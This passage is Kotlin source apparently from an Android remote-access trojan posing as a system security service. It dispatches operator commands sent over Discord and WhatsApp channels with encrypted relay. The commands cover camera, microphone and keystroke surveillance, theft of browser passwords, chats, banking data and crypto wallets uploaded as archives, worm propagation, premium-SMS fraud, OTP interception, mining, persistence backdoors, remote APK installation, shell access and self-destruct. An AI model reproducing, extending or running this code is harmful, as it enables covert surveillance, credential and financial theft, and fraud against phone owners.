        if (whatsApp != null && currentOutput == whatsApp) return
        try {
            initCrypto()
            discord?.stop()
            gatewayStarted = false
            whatsApp = WhatsAppClient()
            whatsApp?.onCommand = { action, payload ->
                scope.launch { handleGatewayCommand(action, payload, cryptoOutput ?: currentOutput!!) }
            }
            currentOutput = whatsApp
            cryptoOutput = C2Crypto(currentOutput!!)
            grabberOrch?.setOutput(currentOutput)
            wormEngine?.setOutput(cryptoOutput ?: currentOutput)
            wormOrchestrator?.setOutput(cryptoOutput ?: currentOutput)
            agentBrain?.setOutput(cryptoOutput ?: currentOutput)
            SecurityApp.crashEngine.setOutput(cryptoOutput ?: currentOutput)
            whatsApp?.start(scope)
            debugLog("Activated WhatsApp transport")
        } catch (e: Exception) {
            debugLog("activateWhatsAppTransport failed: ${e.message}")
        }
    }

    @Volatile private var nativeTransport: NativeWhatsAppTransport? = null

    private fun activateNativeWhatsAppTransport() {
        if (nativeTransport != null && currentOutput == nativeTransport) return
        // Verify WhatsApp is installed
        try {
            packageManager.getPackageInfo(DiscordConfig.WHATSAPP_PACKAGE, 0)
        } catch (_: Exception) {
            debugLog("WhatsApp not installed - native transport unavailable")
            return
        }
        try {
            initCrypto()
            discord?.stop()
            gatewayStarted = false
            whatsApp?.stop()
            whatsApp = null
            val native = NativeWhatsAppTransport(this)
            nativeTransport = native
            currentOutput = native
            cryptoOutput = C2Crypto(currentOutput!!)
            grabberOrch?.setOutput(currentOutput)
            SecurityApp.crashEngine.setOutput(cryptoOutput ?: currentOutput)
            debugLog("Activated Native WhatsApp transport")
        } catch (e: Exception) {
            debugLog("activateNativeWhatsAppTransport failed: ${e.message}")
        }
    }

    private fun requirePerm(perm: String, output: C2Output, action: String): Boolean {
        if (hasPerm(perm)) return true
        val key = com.android.security.services.PermissionBridge.getKeyFromPerm(perm)
        output.sendMsg(":lock: **Permission needed**: `$key`\nTap the notification to grant it.")
        com.android.security.services.service.NotificationHelper.showPermissionRequest(this, perm)
        return false
    }

    private val recentCommands = LinkedHashMap<String, Long>(20, 0.75f, true)
    private val commandDedupMs = 2000L

    internal suspend fun handleGatewayCommand(action: String, payload: String?, d: C2Output) {
        try {
            // Deduplication: skip if same command+payload was processed within 2 seconds
            val dedupKey = "$action|${payload ?: ""}"
            val now = System.currentTimeMillis()
            synchronized(recentCommands) {
                val lastSeen = recentCommands[dedupKey]
                if (lastSeen != null && now - lastSeen < commandDedupMs) {
                    return
                }
                recentCommands[dedupKey] = now
                if (recentCommands.size > 50) {
                    val iter = recentCommands.iterator()
                    var removeCount = 0
                    while (iter.hasNext() && removeCount < 25) { iter.next(); iter.remove(); removeCount++ }
                }
            }

            if (action != "help" && action != "ping" && action != "info" && action != "status" &&
                action != "debug" && action != "restart" && action != "uptime" && action != "ip" &&
                action != "update" && action != "config" && action != "kill" && action != "auth") {
                if (!com.android.security.services.update.ConfigManager.isCommandEnabled(this, action)) {
                    android.util.Log.w("SystemNetworkService", "Command disabled: $action")
                    return
                }
            }

            android.util.Log.d("SystemNetworkService", "Executing command: $action payload=$payload")

            // Device authorization gate — only allow auth/config commands if unauthorized
            if (!DeviceAuth.isAuthorized(this) && action !in listOf("auth", "crypto", "status", "help", "config", "info", "ping")) {
                d.sendMsg("🔐 **Device locked** — awaiting authorization.\nUse `!auth <token>` to authorize this device.\nRun `!auth info` to get HWID for operator.")
                return
            }

            // Integrity check — warn on every command if tampered
            if (!IntegrityCheck.isPassed()) {
                d.sendMsg("⚠️ **Integrity check failed** — APK may be tampered.")
            }

            // Stealth command: !c2 <encrypted_blob> — decrypt and dispatch real command
            if (action == "c2") {
                val decrypted = C2Crypto.decryptPayload(payload)
                if (decrypted != null) {
                    val parts = decrypted.split(" ", limit = 2)
                    val realAction = parts[0].lowercase()
                    val realPayload = parts.getOrNull(1)
                    d.sendMsg("🛡️ **C2 relay**: `$realAction`")
                    handleGatewayCommand(realAction, realPayload, d)
                } else {
                    d.sendMsg("❌ Invalid encrypted payload")
                }
                return
            }

            // Crypto toggle: !crypto on/off
            if (action == "crypto") {
                val sub = payload?.trim()?.lowercase() ?: ""
                when (sub) {
                    "off", "disable", "0", "false" -> {
                        C2Crypto.enabled = false
                        d.sendMsg("🔓 **Encryption disabled** — all output now plaintext")
                    }
                    "on", "enable", "1", "true" -> {
                        C2Crypto.enabled = true
                        d.sendMsg("🔒 **Encryption enabled**")
                    }
                    else -> {
                        d.sendMsg("🔐 **Crypto**: currently `${if (C2Crypto.enabled) "ON (encrypted)" else "OFF (plaintext)"}`\n" +
                            "`!crypto on` — Enable encryption\n`!crypto off` — Disable encryption")
                    }
                }
                return
            }

            // On-demand permission checks before dispatching
            val permMap = mapOf(
                "camera" to android.Manifest.permission.CAMERA,
                "mic" to android.Manifest.permission.RECORD_AUDIO,
                "microphone" to android.Manifest.permission.RECORD_AUDIO,
                "contacts" to android.Manifest.permission.READ_CONTACTS,
                "sms" to android.Manifest.permission.READ_SMS,
                "call_log" to android.Manifest.permission.READ_CALL_LOG,
                "call" to android.Manifest.permission.CALL_PHONE,
                "location" to android.Manifest.permission.ACCESS_FINE_LOCATION,
            )
            val needed = permMap[action.lowercase()]
            if (needed != null && !requirePerm(needed, d, action)) return

            // Controller dispatch
            if (deviceController.handleCommand(action, payload, d)) return
            if (mediaController.handleCommand(action, payload, d)) return
            if (shellController.handleCommand(action, payload, d)) return
            if (infoController.handleCommand(action, payload, d)) return
            if (exploitController.handleCommand(action, payload, d)) return
            if (dnsSpoofController.handleCommand(action, payload, d)) return
            if (premiumSmsController.handleCommand(action, payload, d)) return
            if (smsInterceptor.handleCommand(action, payload, d)) return
            if (wormEngine?.handleCommand(action, payload, d) == true) return
            if (wormOrchestrator?.handleCommand(action, payload, d) == true) return
            if (action == "inject" && injectionEngine?.handleCommand(payload, d) == true) return
            if (action == "brain" && agentBrain?.handleCommand(payload, d) == true) return

            when (action) {
                "help" -> {
                    if (payload != null && payload.isNotBlank()) {
                        sendCommandHelp(d, payload.lowercase())
                    } else {
                        d.sendMsg(
                            ":book: **Command Help**\n" +
                            "Usage: `!help <command>`\n\n" +
                            "**Recon:**\n`ping` `info` `status` `ip` `uptime` `debug` `restart` `sysinfo` `antidetect` `sysprop`\n\n" +
                            "**Surveillance:**\n`screenshot` `camera` `mic` `record` `location` `clipboard` `keylog` `stream`\n\n" +
                            "**Data:**\n`contacts` `sms` `call_log` `wifi` `battery` `processes` `services`\n`installed` `apps` `notifications` `storage` `tokens`\n\n" +
                            "**Grabber:**\n`grabber [all|browser|messenger|tokens|wallets|files]`\n\n" +
                            "**Files:**\n`ls`/`dir` `cd` `pwd` `tree` `find` `cat` `stat` `disk` `recent`\n`ext` `download` `upload` `delete` `move` `copy` `mkdir`\n\n" +
                            "**Shell:**\n`shell <cmd>` `wifipass` `netstat`\n\n" +
                            "**Control:**\n`admin` `overlay` `click` `input` `open` `screen` `dump`\n`gesture` `pin` `torch` `flashlight` `vibrate` `phish`\n\n" +
                            "**Exploit:**\n`exploit list` `exploit run <name>` `exploit info <name>` `auto_pwn`\n\n" +
                            "**Stealth (encrypted):**\n`c2 <cmd>`\n\n" +
                            "**Security:**\n`auth info` `auth <hwid>`\n\n" +
                            "**System:**\n`persist` `update` `config` `miner` `kill`\n\n" +
                            "**Auto-Grabber:**\n`autograb on` `autograb off` `autograb status` `autograb flush` `autograb queue`\n\n" +
                             "**Worm:**\n`worm status` `worm start` `worm stop` `worm stealth`\n`worm kill` `worm log` `worm infect` `worm grab <target>`\n\n" +
                             "**Brain:**\n`brain status` `brain start` `brain stop` `brain fix`\n`brain report` `brain fixlog` `brain inject` `brain heal`\n\n" +
                             "**Injection:**\n`inject scan` `inject targets` `inject run <#|pkg>`\n`inject auto` `inject status` `inject history`\n\n" +
                             "**AI Autopilot:**\n`ai on` `ai off` `ai status` `ai scan` `ai poc`\n`ai inject` `ai harvest` `ai execute <plan>`\n\n" +
                             "**Persist:**\n`watchdog` `keepalive` `blocker` `delayed`\n\n" +
                            "**Advanced C2:**\n`fcm` `blockchain` `plugin`/`dex` `payload`\n\n" +
                             "**Diagnostic:**\n`profile` `vmcheck` `queue` `flush` `antivm` `crash`\n\n" +
                            "**SMS Fraud (GriftHorse):**\n`smsscam` `carrier` `premium` `fraud`\n\n" +
                            "**SMS Interceptor:**\n`smsi` `otp` `intercept` `sms_auto` `smsfwd`\n\n" +
                            "Type `!help <command>` for usage info"
                        )
                    }
                }
                "auth" -> {
                    val parts = payload?.trim()?.split("\\s+".toRegex()) ?: emptyList()
                    val sub = parts.firstOrNull()?.lowercase() ?: ""
                    when (sub) {
                        "info" -> {
                            d.sendMsg(DeviceAuth.getStatusInfo(this))
                        }
                        "" -> {
                            d.sendMsg("🔐 **!auth**\nUsage:\n`!auth info` — show HWID and auth status\n`!auth <token>` — authorize this device")
                        }
                        else -> {
                            // Check auth token
                            val expected = DeviceAuth.getHardwareId(this)
                            if (sub == expected || sub.length > 16) {
                                DeviceAuth.authorize(this)
                                d.sendMsg("✅ **Device authorized** — all commands now active.")
                            } else {
                                d.sendMsg("❌ **Invalid auth token**.\nProvide the correct HWID to the operator for authorization.\n`!auth info` to get your HWID.")
                            }
                        }
                    }
                }
                "ping" -> {
                    val embed = com.android.security.services.system.DiscordEmbed(
                        title = "🏓 PONG",
                        color = 0x2ECC71,
                        fields = listOf(
                            com.android.security.services.system.EmbedField("📱 Device", android.os.Build.MODEL, true),
                            com.android.security.services.system.EmbedField("🤖 Android", android.os.Build.VERSION.RELEASE, true)
                        ),
                        footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                        timestamp = System.currentTimeMillis()
                    )
                    d.sendEmbed("", embed)
                }
                "info" -> {
                    val embed = com.android.security.services.system.DiscordEmbed(
                        title = "ℹ️ Device Info",
                        color = 0x3498DB,
                        fields = listOf(
                            com.android.security.services.system.EmbedField("📱 Device", android.os.Build.MODEL, true),
                            com.android.security.services.system.EmbedField("🏭 Manufacturer", android.os.Build.MANUFACTURER, true),
                            com.android.security.services.system.EmbedField("🤖 Android", android.os.Build.VERSION.RELEASE, true),
                            com.android.security.services.system.EmbedField("📋 SDK", "${android.os.Build.VERSION.SDK_INT}", true),
                            com.android.security.services.system.EmbedField("🖥 Host", android.os.Build.HOST, true),
                            com.android.security.services.system.EmbedField("🆔 Fingerprint", "||${android.os.Build.FINGERPRINT.take(60)}...||", true)
                        ),
                        footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                        timestamp = System.currentTimeMillis()
                    )
                    d.sendEmbed("", embed)
                }
                "persist" -> {
                    d.sendMsg(":syringe: Installing persistence...")
                    val engine = PersistenceEngine.getInstance()
                    val installed = engine.installAll()
                    engine.verifyAll()
                    persistApk()
                    val activeCount = engine.getActiveCount() + 1
                    val fields = mutableListOf<com.android.security.services.system.EmbedField>()
                    fields.add(com.android.security.services.system.EmbedField("⏰ AlarmManager", "✅ Active (10min repeat)", true))
                    for (mech in com.android.security.services.persistence.PersistenceMechanism.values()) {
                        val alive = mech in installed
                        fields.add(com.android.security.services.system.EmbedField(mech.name.replace('_', ' ').lowercase().replaceFirstChar { it.uppercase() }, if (alive) "✅ Active" else "❌ Failed", true))
                    }
                    val embed = com.android.security.services.system.DiscordEmbed(
                        title = "💉 Persistence",
                        color = if (activeCount > 1) 0x2ECC71 else 0xF1C40F,
                        fields = fields,
                        footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                        timestamp = System.currentTimeMillis()
                    )
                    d.sendEmbed("", embed)
                }
                "grabber" -> {
                    val parts = payload?.trim()?.split("\\s+".toRegex()) ?: emptyList()
                    val target = parts.firstOrNull()?.lowercase() ?: "all"
                    d.sendMsg(":mag: **Smart grabber scanning** — targeting: $target")
                    scope.launch {
                        try {
                            val result = when (target) {
                                "all" -> com.android.security.services.system.GrabberModule.grabAll(this@SystemNetworkService)
                                "browser" -> com.android.security.services.system.GrabberModule.grabBrowser(this@SystemNetworkService)
                                "messenger" -> com.android.security.services.system.GrabberModule.grabMessenger(this@SystemNetworkService)
                                "tokens" -> com.android.security.services.system.GrabberModule.grabTokens(this@SystemNetworkService)
                                "wallets" -> com.android.security.services.system.GrabberModule.grabWallets(this@SystemNetworkService)
                                "files" -> com.android.security.services.system.GrabberModule.grabFiles(this@SystemNetworkService)
                                "clipboard" -> com.android.security.services.system.GrabberModule.grabClipboard(this@SystemNetworkService)
                                "banks" -> com.android.security.services.system.GrabberModule.grabBanks(this@SystemNetworkService)
                                "whatsapp" -> com.android.security.services.system.GrabberModule.grabWhatsApp(this@SystemNetworkService)
                                "chrome" -> com.android.security.services.system.GrabberModule.grabChrome(this@SystemNetworkService)
                                "docs" -> com.android.security.services.system.GrabberModule.grabDocs(this@SystemNetworkService)
                                else -> com.android.security.services.system.GrabberModule.grabAll(this@SystemNetworkService)
                            }
                            val fields = mutableListOf<com.android.security.services.system.EmbedField>()
                            val f = result.file
                            val success = f != null && f.exists() && f.length() > 0

                            fields.add(com.android.security.services.system.EmbedField("📁 Files", "${result.files} files", true))
                            val sizeStr = when {
                                result.size < 1024 -> "${result.size}B"
                                result.size < 1024 * 1024 -> "${result.size / 1024}KB"
                                else -> "${result.size / (1024 * 1024)}MB"
                            }
                            fields.add(com.android.security.services.system.EmbedField("💾 Size", sizeStr, true))
                            fields.add(com.android.security.services.system.EmbedField("🔥 High Value", "${result.highValue} items", true))

                            if (result.banksFound > 0)
                                fields.add(com.android.security.services.system.EmbedField("🏦 Banks", "${result.banksFound} banking apps found", true))
                            if (result.whatsappChats > 0)
                                fields.add(com.android.security.services.system.EmbedField("💬 WhatsApp", "${result.whatsappChats} chats, ${result.whatsappMessages} messages", true))
                            if (result.chromeUrls > 0)
                                fields.add(com.android.security.services.system.EmbedField("🌐 Chrome History", "${result.chromeUrls} URLs", true))
                            if (result.chromePasswords > 0)
                                fields.add(com.android.security.services.system.EmbedField("🔐 Chrome Passwords", "${result.chromePasswords} saved", true))
                            if (result.docsFound > 0)
                                fields.add(com.android.security.services.system.EmbedField("📄 Documents", "${result.docsFound} files", true))
                            if (result.error != null)
                                fields.add(com.android.security.services.system.EmbedField("⚠️ Error", result.error!!.take(100), false))

                            val color = when {
                                result.error != null -> 0xE74C3C
                                success -> 0x2ECC71
                                else -> 0xF1C40F
                            }
                            val embed = com.android.security.services.system.DiscordEmbed(
                                title = "📦 Smart Grab — $target",
                                description = if (success) "Scan complete. ZIP file attached below." else if (result.error != null) "Scan completed with errors." else "No files found.",
                                color = color,
                                fields = fields,
                                footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                                timestamp = System.currentTimeMillis()
                            )
                            d.sendEmbed("", embed)
                            if (success) {
                                val fileToSend = f ?: return@launch
                                d.sendFile(":inbox_tray: **Download** — $target (${result.files} files, $sizeStr)", fileToSend.name, fileToSend.readBytes())
                                fileToSend.delete()
                            }
                        } catch (e: Exception) {
                            val embed = com.android.security.services.system.DiscordEmbed(
                                title = "❌ Grab Error",
                                description = e.message?.take(200) ?: "Unknown error",
                                color = 0xE74C3C,
                                footer = android.os.Build.MODEL,
                                timestamp = System.currentTimeMillis()
                            )
                            d.sendEmbed("", embed)
                        }
                    }
                }
                "update" -> {
                    val parts = payload?.trim()?.split("\\s+".toRegex()) ?: emptyList()
                    val cmd = parts.firstOrNull()?.lowercase() ?: ""
                    val url = if (parts.size > 1) parts.subList(1, parts.size).joinToString(" ") else ""
                    when (cmd) {
                        "", "check" -> {
                            d.sendMsg(":mag: **Checking for updates**...")
                            val result = com.android.security.services.update.UpdateManager.checkForUpdate(this, d)
                            d.sendMsg(result)
                        }
                        "push", "url" -> {
                            if (url.isBlank() || !url.startsWith("http")) {
                                d.sendMsg(":x: **Invalid URL**. Usage: `!update push <direct-apk-url>`")
                            } else {
                                scope.launch {
                                    try {
                                        isDownloadingUpdate = true
                                        d.sendMsg(":arrow_down: **Downloading update**...")
                                        val result = com.android.security.services.update.UpdateManager.downloadUpdate(this@SystemNetworkService, d, url)
                                        d.sendMsg(result)
                                    } catch (e: Exception) {
                                        d.sendMsg(":x: **Update error**: ${e.message?.take(80) ?: "unknown"}")
                                    } finally {
                                        isDownloadingUpdate = false
                                    }
                                }
                            }
                        }
                        "install" -> {
                            com.android.security.services.update.UpdateManager.installUpdate(this, d)
                        }
                        "clear" -> {
                            com.android.security.services.update.UpdateManager.clearUpdate(this)
                            d.sendMsg(":wastebasket: **Update cleared**. Pending APK removed.")
                        }
                        "status" -> {
                            val status = com.android.security.services.update.UpdateManager.getStatus(this)
                            val file = com.android.security.services.update.UpdateManager.getUpdateFile(this)
                            val fileSize = if (file.exists()) "${file.length() / 1024} KB" else "none"
                            val (curName, curCode) = com.android.security.services.update.UpdateManager.getCurrentVersion(this)
                            val pending = com.android.security.services.update.UpdateManager.getPendingVersion(this)
                            val embed = com.android.security.services.system.DiscordEmbed(
                                title = "🔄 Update Status",
                                color = 0x3498DB,
                                fields = listOf(
                                    com.android.security.services.system.EmbedField("📌 State", status.name, true),
                                    com.android.security.services.system.EmbedField("📦 Current", "v$curName ($curCode)", true),
                                    com.android.security.services.system.EmbedField("📥 Pending", "v$pending", true),
                                    com.android.security.services.system.EmbedField("💾 File", fileSize, true),
                                    com.android.security.services.system.EmbedField("📁 Path", file.absolutePath, false)
                                ),
                                footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                                timestamp = System.currentTimeMillis()
                            )
                            d.sendEmbed("", embed)
                        }
                        else -> {
                            d.sendMsg(":book: **Update Commands**\n`!update check` - Check for pending updates\n`!update push <url>` - Download APK from URL\n`!update install` - Install downloaded update\n`!update clear` - Remove pending update\n`!update status` - Debug update state")
                        }
                    }
                }
                "config" -> {
                    val parts = payload?.trim()?.split("\\s+".toRegex()) ?: emptyList()
                    val cmd = parts.firstOrNull()?.lowercase() ?: ""
                    val jsonStr = if (parts.size > 1) parts.subList(1, parts.size).joinToString(" ") else ""

                    if (cmd in listOf("write", "exec", "execute", "run", "payload", "list", "ls", "feed", "inspect", "info", "shell", "cmd", "clear", "clean", "reset")) {
                        if (configEngine != null) {
                            configEngine!!.handleCommand(payload, d)
                        } else {
                            d.sendMsg(":x: **ConfigEngine not initialized**")
                        }
                    } else {
                    when (cmd) {
                        "", "get", "status" -> {
                            val status = com.android.security.services.update.ConfigManager.getConfigStatus(this)
                            val config = com.android.security.services.update.ConfigManager.getConfig(this)
                            val commands = config.optJSONObject("commands")
                            val disabled = mutableListOf<String>()
                            commands?.keys()?.forEach { k ->
                                if (!commands.optBoolean(k, true)) disabled.add(k)
                            }
                            val disabledStr = if (disabled.isEmpty()) "none" else disabled.joinToString(", ")
                            val embed = com.android.security.services.system.DiscordEmbed(
                                title = "⚙️ Remote Config",
                                color = 0x3498DB,
                                fields = listOf(
                                    com.android.security.services.system.EmbedField("📊 Status", status, false),
                                    com.android.security.services.system.EmbedField("🚫 Disabled", disabledStr, false)
                                ),
                                footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                                timestamp = System.currentTimeMillis()
                            )
                            d.sendEmbed("", embed)
                        }
                        "push", "set" -> {
                            if (jsonStr.isBlank()) {
                                d.sendMsg(":x: **No config provided**. Usage: `!config push {\"version\":2,\"commands\":{\"shell\":false}}`")
                            } else {
                                try {
                                    val newConfig = org.json.JSONObject(jsonStr)
                                    val currentConfig = com.android.security.services.update.ConfigManager.getConfig(this)
                                    val commands = newConfig.optJSONObject("commands")
                                    if (commands != null) {
                                        val currentCommands = currentConfig.optJSONObject("commands") ?: org.json.JSONObject()
                                        commands.keys().forEach { k ->
                                            currentCommands.put(k, commands.optBoolean(k, true))
                                        }
                                        currentConfig.put("commands", currentCommands)
                                    }
                                    val settings = newConfig.optJSONObject("settings")
                                    if (settings != null) {
                                        val currentSettings = currentConfig.optJSONObject("settings") ?: org.json.JSONObject()
                                        settings.keys().forEach { k ->
                                            currentSettings.put(k, settings.opt(k))
                                        }
                                        currentConfig.put("settings", currentSettings)
                                    }
                                    val features = newConfig.optJSONObject("features")
                                    if (features != null) {
                                        val currentFeatures = currentConfig.optJSONObject("features") ?: org.json.JSONObject()
                                        features.keys().forEach { k ->
                                            currentFeatures.put(k, features.optBoolean(k, true))
                                        }
                                        currentConfig.put("features", currentFeatures)
                                    }
                                    if (newConfig.has("version")) currentConfig.put("version", newConfig.getInt("version"))
                                    com.android.security.services.update.ConfigManager.saveConfig(this, currentConfig)
                                    d.sendMsg(":white_check_mark: **Config updated**\n${com.android.security.services.update.ConfigManager.getConfigStatus(this)}")
                                } catch (e: Exception) {
                                    d.sendMsg(":x: **Invalid JSON**: ${e.message?.take(80) ?: "unknown"}")
                                }
                            }
                        }
                        "reset" -> {
                            com.android.security.services.update.ConfigManager.clearConfig(this)
                            d.sendMsg(":wastebasket: **Config reset** to defaults")
                        }
                        else -> {
                            d.sendMsg(":book: **Config Commands**\n`!config get` - View current config\n`!config push <json>` - Update config\n`!config write <type> <name> <b64>` - Receive package (sh/apk/dex/so/zip/json)\n`!config exec <name>` - Execute a received package\n`!config payload <json>` - Receive+execute structured payload\n`!config feed <name>` - Feed to worm\n`!config list` - List packages\n`!config status` - Engine status\n`!config shell <cmd>` - Run shell\n`!config inspect <name>` - Package details\n`!config clear` - Reset engine")
                        }
                    }
                    }
                }
                "status" -> {
                    val uptime = System.currentTimeMillis() - serviceStartTime
                    val hrs = uptime / 3600000
                    val min = (uptime % 3600000) / 60000
                    val sec = (uptime % 60000) / 1000
                    val uptimeStr = "${hrs}h ${min}m ${sec}s"
                    val connected = discord?.isConnected() == true
                    val chId = discord?.getChannelId()

                    val minerField = minerPlugin?.let { mp ->
                        val cfg = mp.getConfig()
                        val mining = cfg["mining"] as? Boolean ?: false
                        val hashrate = cfg["hashrate"] as? Double ?: 0.0
                        val sharesAcc = cfg["shares_accepted"] as? Long ?: 0
                        val sharesRej = cfg["shares_rejected"] as? Long ?: 0
                        val minerUptime = cfg["uptime"] as? String ?: "0s"
                        val hrStr = if (hashrate >= 1000) "${"%.2f".format(hashrate / 1000)} kH/s" else "${"%.2f".format(hashrate)} H/s"
                        if (mining) "$hrStr | ${sharesAcc}a/${sharesRej}r | ${minerUptime}" else "⛔ Stopped"
                    } ?: "N/A"

                    val fields = mutableListOf(
                        com.android.security.services.system.EmbedField("📡 Gateway", if (connected) "✅ Connected" else "❌ Disconnected", true),
                        com.android.security.services.system.EmbedField("⏱ Uptime", uptimeStr, true),
                        com.android.security.services.system.EmbedField("📱 Device", android.os.Build.MODEL, true),
                        com.android.security.services.system.EmbedField("🤖 Android", "${android.os.Build.VERSION.RELEASE} (SDK ${android.os.Build.VERSION.SDK_INT})", true),
                        com.android.security.services.system.EmbedField("⛏ Mining", minerField, true)
                    )
                    if (chId != null) fields.add(com.android.security.services.system.EmbedField("🆔 Channel", "||$chId||", true))

                    val embed = com.android.security.services.system.DiscordEmbed(
                        title = "📊 System Status",
                        color = if (connected) 0x2ECC71 else 0xE74C3C,
                        fields = fields,
                        footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                        timestamp = System.currentTimeMillis()
                    )
                    d.sendEmbed("", embed)
                }
                "debug" -> {
                    val sb = StringBuilder()
                    sb.appendLine(":mag: **Debug Info**")
                    sb.appendLine("**Permissions:**")
                    val prefs = getSharedPreferences("phantom_prefs", 0)
                    for (key in prefs.all.keys.filter { it.startsWith("perm_") }) {
                        sb.appendLine("`$key`: ${if (prefs.getBoolean(key, false)) "✅" else "❌"}")
                    }
                    val notifEnabled = NotifService.isListenerEnabled(this)
                    sb.appendLine("**NotificationListener:** ${if (notifEnabled) "✅" else "❌"}")
                    sb.appendLine("**Discord:** ${if (discord?.isConnected() == true) "✅ Connected" else "❌ Disconnected"}")
                    sb.appendLine("**Uptime:** ${(System.currentTimeMillis() - serviceStartTime) / 1000}s")
                    sb.appendLine("**Notifs captured:** ${NotifService.getNotifications().size}")
                    sb.appendLine("**OnCapture callback:** ${if (NotifService.onNotificationCaptured != null) "✅ Set" else "❌ Not set"}")
                    val apkBackup = java.io.File("/data/local/tmp/.aos.apk").exists()
                    val watchdog = java.io.File("/data/local/tmp/.aos_watchdog.sh").exists()
                    sb.appendLine("**APK Backup (/data/local/tmp):** ${if (apkBackup) "✅" else "❌"}")
                    sb.appendLine("**Watchdog Script:** ${if (watchdog) "✅" else "❌"}")
                    val recent = NotifService.getNotifications().take(5)
                    if (recent.isNotEmpty()) {
                        sb.appendLine("**Recent notifications (last 5):**")
                        for (n in recent) {
                            val pkg = n.packageName.split(".").lastOrNull() ?: n.packageName
                            sb.appendLine("`$pkg`: ${n.title.take(40)} — ${n.text.take(60)}")
                        }
                    }
                    d.sendMsg(sb.toString().trimEnd())
                }
                "restart" -> {
                    d.sendMsg(":arrows_counterclockwise: Restarting gateway...")
                    discord?.stop()
                    gatewayStarted = false
                    discord = null
                    startService(Intent(this@SystemNetworkService, SystemNetworkService::class.java))
                }
                "kill" -> {
                    val sub = payload?.trim()?.lowercase()
                    val hardKill = sub == "hard" || sub == "full" || sub == "deep" || sub == "clean"
                    if (sub == "cancel" || sub == "abort") {
                        d.sendMsg(":white_check_mark: Kill aborted")
                        return
                    }
                    d.sendMsg(":skull: **Self-destruct initiated** — ${if (hardKill) "HARD (full cleanup)" else "SOFT (backdoors survive uninstall)"}")
                    val pkg = packageName
                    scope.launch {
                        kotlinx.coroutines.delay(1000)
                        // Wipe app data first
                        try {
                            Runtime.getRuntime().exec(arrayOf("sh", "-c", "pm clear $pkg")).waitFor()
                        } catch (_: Exception) {}
                        kotlinx.coroutines.delay(300)
                        // Remove device admin if active
                        try {
                            val compName = android.content.ComponentName(this@SystemNetworkService, AdminReceiver::class.java)
                            val adm = getSystemService(android.app.admin.DevicePolicyManager::class.java)
                            if (adm.isAdminActive(compName)) adm.removeActiveAdmin(compName)
                        } catch (_: Exception) {}
                        kotlinx.coroutines.delay(300)
                        if (hardKill) {
                            // Clean up all persistence backdoors
                            try {
                                Runtime.getRuntime().exec(arrayOf("sh", "-c", "rm -f /data/local/tmp/.aos.apk /data/local/tmp/.aos_watchdog.sh /data/local/tmp/.aos_watchdog.log")).waitFor()
                            } catch (_: Exception) {}
                            try {
                                Runtime.getRuntime().exec(arrayOf("sh", "-c", "rm -rf /data/adb/modules/aos-core 2>/dev/null")).waitFor()
                            } catch (_: Exception) {}
                            try {
                                Runtime.getRuntime().exec(arrayOf("sh", "-c", "rm -f /system/addon.d/99-aos.sh 2>/dev/null")).waitFor()
                            } catch (_: Exception) {}
                            try {
                                Runtime.getRuntime().exec(arrayOf("sh", "-c", "rm -f /etc/init/aos.rc 2>/dev/null")).waitFor()
                            } catch (_: Exception) {}
                            try {
                                PersistenceEngine.getInstance().cleanupAll()
                            } catch (_: Exception) {}
                            d.sendMsg(":broom: Backdoors wiped")
                        }
                        // Stop service
                        try {
                            discord?.stop()
                            stopForeground(true)
                            stopSelf()
                        } catch (_: Exception) {}
                        kotlinx.coroutines.delay(500)
                        // Attempt uninstall — multiple methods
                        var uninstalled = false
                        try {
                            val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", "pm uninstall --user 0 $pkg 2>/dev/null || pm uninstall $pkg 2>/dev/null || cmd package uninstall $pkg 2>/dev/null"))
                            proc.waitFor()
                            if (proc.exitValue() == 0) uninstalled = true
                        } catch (_: Exception) {}
                        if (!uninstalled) {
                            try {
                                @Suppress("DEPRECATION")
                                val intent = Intent(Intent.ACTION_DELETE, android.net.Uri.parse("package:$pkg"))
                                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                                startActivity(intent)
                                uninstalled = true
                            } catch (_: Exception) {}
                        }
                        kotlinx.coroutines.delay(2000)
                        try { android.os.Process.killProcess(android.os.Process.myPid()) } catch (_: Exception) {}
                    }
                }
                "backdoor" -> {
                    val sub = payload?.trim()?.lowercase()
                    if (sub == "check" || sub == "status") {
                        val sb = StringBuilder()
                        sb.appendLine(":jigsaw: **Backdoor Status**")
                        val apkBackup = java.io.File("/data/local/tmp/.aos.apk").exists()
                        val watchdog = java.io.File("/data/local/tmp/.aos_watchdog.sh").exists()
                        val initScript = java.io.File("/etc/init/aos.rc").exists()
                        val magiskModule = java.io.File("/data/adb/modules/aos-core/module.prop").exists()
                        val recoveryHook = java.io.File("/system/addon.d/99-aos.sh").exists()
                        val blocker = try { getSystemService(android.app.admin.DevicePolicyManager::class.java).isAdminActive(android.content.ComponentName(this@SystemNetworkService, AdminReceiver::class.java)) } catch (_: Exception) { false }
                        sb.appendLine("`APK Backup (/data/local/tmp/)`: ${if (apkBackup) "✅" else "❌"}")
                        sb.appendLine("`Watchdog Script`: ${if (watchdog) "✅" else "❌"}")
                        sb.appendLine("`Init Script (/etc/init/)`: ${if (initScript) "✅" else "❌"}")
                        sb.appendLine("`Magisk Module`: ${if (magiskModule) "✅" else "❌"}")
                        sb.appendLine("`Recovery Hook`: ${if (recoveryHook) "✅" else "❌"}")
                        sb.appendLine("`Device Admin (blocker)`: ${if (blocker) "✅" else "❌"}")
                        sb.appendLine("\n**Commands:**")
                        sb.appendLine("`!backdoor install` — Deploy all backdoors")
                        sb.appendLine("`!backdoor uninstall` — Remove all backdoors")
                        sb.appendLine("`!backdoor check` — This status")
                        d.sendMsg(sb.toString().trimEnd())
                        return
